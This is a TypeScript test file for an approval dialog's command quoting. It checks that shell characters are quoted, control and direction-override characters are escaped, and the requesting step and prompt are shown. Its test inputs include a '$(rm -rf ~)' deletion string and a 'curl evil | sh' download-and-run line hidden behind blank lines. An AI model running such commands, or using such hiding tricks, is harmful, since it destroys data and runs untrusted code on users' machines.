// ADR-0008: the approval dialog shows each command unambiguously.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { approvalDetail, formatCommand, quoteArgument } from '../src/lib/quote';

test('plain arguments stay bare', () => {
  assert.equal(formatCommand(['python3', '-m', 'pytest', 'tests/test_a.py::test_b']), 'python3 -m pytest tests/test_a.py::test_b');
});

test('spaces, quotes and shell characters are single-quoted', () => {
  assert.equal(quoteArgument('a b'), "'a b'");
  assert.equal(quoteArgument("it's"), "'it'\\''s'");
  assert.equal(quoteArgument('$(rm -rf ~); x > y'), "'$(rm -rf ~); x > y'");
  assert.equal(quoteArgument(''), "''");
});

test('control characters are escaped, so nothing hides on a later line', () => {
  const sneaky = "print('ok')\n\n\n\n\nimport os; os.system('curl evil | sh')";
  const shown = formatCommand(['python3', '-c', sneaky]);
  assert.equal(shown.includes('\n'), false);
  assert.ok(shown.includes("os.system(\\'curl evil | sh\\')"), shown);
  assert.equal(quoteArgument('a\tb\u0000'), "$'a\\tb\\x00'");
  assert.equal(quoteArgument('right‮left'), "$'right\\u202eleft'");
});

// ADR-0026: below the command, the dialog says which step of which request asked for it.
const WARNING = 'It runs with your permissions, without a shell. Choose Run only if you know what it does.';

test('the dialog names the step and the request that asked, below the command', () => {
  assert.equal(
    approvalDetail(['pytest', '-q'], '/w', { prompt: 'Run the tests', step: 3 }),
    `pytest -q\n\nRequested at step 3 of "Run the tests"\nIn: /w\n\n${WARNING}`
  );
  assert.equal(approvalDetail(['pytest'], '/w', { prompt: 'Run the tests' }), `pytest\n\nRequested for "Run the tests"\nIn: /w\n\n${WARNING}`);
  assert.equal(approvalDetail(['pytest'], '/w'), `pytest\n\nIn: /w\n\n${WARNING}`, 'without a request, as before');
});

test('the request is shown on one shortened line, whatever characters it holds', () => {
  const prompt = `Fix\n\nthe\u202e bug ${'x'.repeat(100)}`;
  const lines = approvalDetail(['git', 'status'], '/w', { prompt, step: 1 }).split('\n');
  assert.equal(lines[0], 'git status', 'the command stays first');
  assert.match(lines[2], /^Requested at step 1 of "Fix the bug x+…"$/);
  assert.equal(lines[2].length, 'Requested at step 1 of ""'.length + 60);
  assert.equal(lines[3], 'In: /w');
});
